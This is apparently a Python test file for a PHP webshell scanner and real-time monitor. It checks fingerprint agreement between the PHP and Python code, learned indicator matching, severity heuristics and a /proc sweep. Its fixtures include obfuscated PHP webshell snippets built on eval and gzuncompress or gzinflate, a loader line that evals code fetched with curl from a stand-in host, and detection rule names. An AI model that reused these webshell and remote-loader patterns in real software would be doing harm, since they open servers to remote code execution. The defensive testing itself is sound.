"""The monitor and the scanner must agree on what a learned fingerprint matches.

LearnedSignatures::shape() in PHP and learned_shape() in monitor.py are two
copies of one function. If they drift, the scanner finds a renamed shell and
the real-time monitor lets the next one through. This runs both on the same
bytes and compares, then checks the monitor matches from a learned file.
"""
import os
import sys
import json
import shutil
import hashlib
import tempfile
import subprocess
import importlib.util

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(HERE)
DAEMON = os.path.join(REPO, 'backend', 'daemon', 'monitor.py')
fails = 0


def ok(cond, what):
    global fails
    print(('  ok   ' if cond else '  FAIL ') + what)
    if not cond:
        fails += 1


tmp = tempfile.mkdtemp()
os.environ.setdefault('SG_ROOT', tmp)
os.environ['SG_LEARNED_FILE'] = os.path.join(tmp, 'learned.json')
spec = importlib.util.spec_from_file_location('sg_monitor_learned', DAEMON)
mon = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mon)

php = os.environ.get('PHP_BIN') or shutil.which('php') or os.path.join(REPO, 'php', 'php.exe')

samples = [
    b"<?php\n$kaXb='ex'.'it';$GjSb='st'.'r'.'_repla'.'ce';$zipq='su'.'bstr';$gyDa='gzuncompr'.'ess';$MUCd='file_'.'get'.'_content'.'s';eval($gyDa($GjSb('xnrkhlcgif','>',$GjSb('zcmxwubhjv','<',$zipq($MUCd( __FILE__ ),-10442)))));$kaXb(0);\n?>\n" + b"\x00\x9c\xff" * 200,
    b'<?php goto PNbTf; Dj3gG: $JDEHm .= "\\67\\x34\\x37"; goto G2QCX; CADRF: $JDEHm .= "\\141\\x32"; $\xe9t\xe9 = 1;',
    b"<?php\n// comment with 'quote\n$a = \"esc \\\" aped\" . 'x\\'y' . 12345;\n  \t$b\t=\r\n 7;",
    b"no php at all, just ?> and text",
    bytes(range(256)) * 4,
    b'<?php\n$p = "' + b'A' * 300000 + b'";\neval(gzinflate($p)); echo 1;\n',
    b'<?php echo 1; ?>\n<html>text after a close tag</html>\n<?php $x = \'y\'; ?>',
]
for i, s in enumerate(samples):
    src = os.path.join(tmp, 's%d.bin' % i)
    with open(src, 'wb') as fh:
        fh.write(s)
    code = ("require '%s'; echo bin2hex(LearnedSignatures::shape(file_get_contents($argv[1])));"
            % os.path.join(REPO, 'backend', 'lib', 'LearnedSignatures.php').replace('\\', '/'))
    try:
        out = subprocess.run([php, '-d', 'display_errors=stderr', '-r',
                              "define('SG_ROOT','%s'); define('SCAN_MAX_SIZE', 52428800);" % tmp.replace('\\', '/')
                              + code, src],
                             stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=60).stdout.decode().strip()
    except (OSError, subprocess.SubprocessError) as e:
        out = 'php failed: %s' % e
    ok(out == mon.learned_shape(s).hex(), 'shape agrees between PHP and the monitor, sample %d' % i)

# Matching from a learned file, as the scanner writes it.
shell = samples[0]
renamed = shell.replace(b'$kaXb', b'$ZzZz').replace(b'$GjSb', b'$Q1').replace(b'\x00\x9c\xff', b'\x01\x9d\xfe')
loader = b"<?php $h = 'www-data.sbs'; $c = curl_exec($x); EvaL(\"?>\" . $c);"
rows = [
    {'kind': 'exact', 'value': hashlib.sha256(shell).hexdigest(), 'from': 'X.webshell'},
    {'kind': 'variant', 'value': hashlib.sha256(mon.learned_shape(shell)).hexdigest(), 'from': 'X.webshell'},
    {'kind': 'ioc', 'value': 'www-data.sbs', 'from': 'SG.WP.remote_code_loader'},
]
with open(os.environ['SG_LEARNED_FILE'], 'w') as fh:
    json.dump(rows, fh)
mon.LEARNED_FILE = os.environ['SG_LEARNED_FILE']

ok(mon.learned_match(shell) == ('SG.Learned.exact.X.webshell', 'medium'), 'monitor: identical copy matched exactly')
ok((mon.learned_match(renamed) or ('',))[0].startswith('SG.Learned.variant.'), 'monitor: renamed copy matched as a variant')
ok((mon.learned_match(b"<?php $u='https://www-data.sbs/a.php';") or ('',))[0].startswith('SG.Learned.ioc.'),
   'monitor: a file talking to the learned server is matched')
ok(mon.learned_match(b"<?php echo 'hello world'; // nothing learned looks like this") is None,
   'monitor: clean code is not matched')
ok(mon.learned_match(b"<?php $u = 'not-www-data.sbs.example';") is None,
   'monitor: a host that merely contains the learned one is not matched')

sev_of = {r[0]: r[1] for r in mon.HEUR}
for name in ('shell_self_tail_decompress', 'remote_code_loader', 'eval_encoded_close_tag',
             'goto_flattened_dropper', 'xncrypt_packed'):
    ok(sev_of.get(name) == 'critical', 'monitor carries %s as critical' % name)
ok(mon.heuristic('/home/a/public_html/x.php', loader) == ('remote_code_loader', 'critical'),
   'monitor: the remote loader rule fires')
ok(mon.interesting('/home/a/public_html/s.com/wp-content/im789b2a/b03'),
   'monitor: extensionless files in the random folders are opened')

# Shipped seed: read alongside this server's file; a "forgotten" row suppresses it.
seed = os.path.join(tmp, 'seed.json')
with open(seed, 'w') as fh:
    json.dump([{'kind': 'ioc', 'value': 'shipped-c2.example', 'from': 'operator-confirmed',
                'source_sha256': 'b' * 64, 'source_shape': ''}], fh)
mon.LEARNED_SEED = seed
mon._learned['mtime'] = None
ok((mon.learned_match(b"<?php $u='https://shipped-c2.example/a.php';") or ('',))[0].startswith('SG.Learned.ioc.'),
   'monitor: a shipped indicator matches')
with open(os.environ['SG_LEARNED_FILE'], 'w') as fh:
    json.dump(rows + [{'kind': 'forgotten', 'source_sha256': 'b' * 64}], fh)
mon._learned['mtime'] = None
ok(mon.learned_match(b"<?php $u='https://shipped-c2.example/a.php';") is None,
   'monitor: a shipped fingerprint the operator forgot stays forgotten')

# The sweep never pauses a customer's own ~/.local program, and does pause a
# self-deleted one in /dev/shm. Linux only: it reads /proc and makes symlinks.
if os.name != 'nt':
    import sqlite3
    conn = sqlite3.connect(':memory:')
    conn.row_factory = sqlite3.Row
    conn.execute('CREATE TABLE settings(key TEXT PRIMARY KEY, value TEXT, updated_at INTEGER)')
    conn.execute('CREATE TABLE security_events(type TEXT, severity TEXT, description TEXT)')
    conn.execute("INSERT INTO settings(key,value) VALUES('auto_quarantine','1')")
    root = tempfile.mkdtemp()
    for pid, target in (('101', '/home/alice/.local/bin/tool (deleted)'), ('102', '/dev/shm/ibus-daemon (deleted)'),
                        ('103', '/usr/bin/php')):
        os.makedirs(os.path.join(root, 'proc', pid))
        os.symlink(target, os.path.join(root, 'proc', pid, 'exe'))
    os.makedirs(os.path.join(root, 'proc', 'self'))
    open(os.path.join(root, 'proc', 'self', 'mounts'), 'w').write('proc /proc proc rw 0 0\n')
    paused = []
    mon.os.kill = lambda pid, sig: paused.append(pid)
    mon._last_sweep = 0
    found = {(k, w): (p, d) for k, w, p, d in mon.system_sweep(conn, now=10**9, root=root)}
    ok(found.get(('proc_from_home_local_deleted', '/home/alice/.local/bin/tool (deleted)')) == (None, False),
       'sweep: a deleted program in ~/.local is reported, not paused')
    ok(found.get(('proc_from_tmp', '/dev/shm/ibus-daemon (deleted)')) == (102, True), 'sweep: a deleted program in /dev/shm is found')
    ok(paused == [102], 'sweep: only the /dev/shm one is paused')
    ok(not any(w == '/usr/bin/php' for _, w in found), 'sweep: an ordinary program is left alone')

shutil.rmtree(tmp, ignore_errors=True)
print('%d failure(s)' % fails)
sys.exit(1 if fails else 0)
